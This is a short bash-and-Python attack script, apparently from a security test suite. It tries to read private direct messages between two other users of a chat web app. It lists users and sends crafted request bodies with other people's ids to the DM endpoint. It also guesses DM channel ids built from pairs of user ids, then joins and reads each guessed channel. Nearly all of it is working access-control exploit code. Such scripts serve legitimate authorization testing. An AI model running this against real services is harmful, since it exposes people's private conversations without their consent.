#!/usr/bin/env bash
# ATTACK: get into a DM between two other users.
# RULE:   a DM is readable by its two users only.
# WHY IT MAY WORK: POST /api/dms opens "the DM with user X" for the caller. A handler that
#         accepts a second user from the body opens a DM between two other people; a DM id
#         built from the two user ids can be computed; and DMs are channels, so a DM that
#         skips the private flag falls under the public-channel rules.
# HOW:    list users through the public profile route, open our own DM with one of them to
#         learn the id format, then ask for DMs between pairs of other users in several body
#         shapes and read every channel id that comes back.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
t, me = outsider()
scout(t)
my_id = str(me.get("id"))
others = [u for u in sorted(KNOWN["users"], key=lambda x: (len(x), x)) if u != my_id][:14]
before = set(KNOWN["channels"])
mine = set()
for u in others[:3]:
    j = post("/api/dms", t, {"user_id": num(u)}).json() or {}
    if isinstance(j, dict) and j.get("channel_id") is not None:
        mine.add(str(j["channel_id"]))
for a in others:
    for b in others:
        if a >= b or not alive(): continue
        for body in ({"user_id": num(a), "other_user_id": num(b)}, {"user_ids": [num(a), num(b)]},
                     {"user_id": num(b), "from_user_id": num(a)}, {"user_id": num(b), "as_user_id": num(a)},
                     {"members": [num(a), num(b)]}):
            post("/api/dms", t, body)
        for m in mine:                       # an id built from two user ids can be rebuilt for another pair
            if my_id in m:
                for g in (m.replace(my_id, a, 1), m.replace(my_id, b, 1)):
                    KNOWN["channels"].add(g)
        for g in (f"dm_{a}_{b}", f"dm-{a}-{b}", f"dm:{a}:{b}", f"{a}_{b}", f"{a}-{b}"):
            KNOWN["channels"].add(g)
for cid in sorted(KNOWN["channels"] - before - mine):
    if not alive(): break
    post(f"/api/channels/{cid}/join", t)
    read_channel(cid, t)
PY
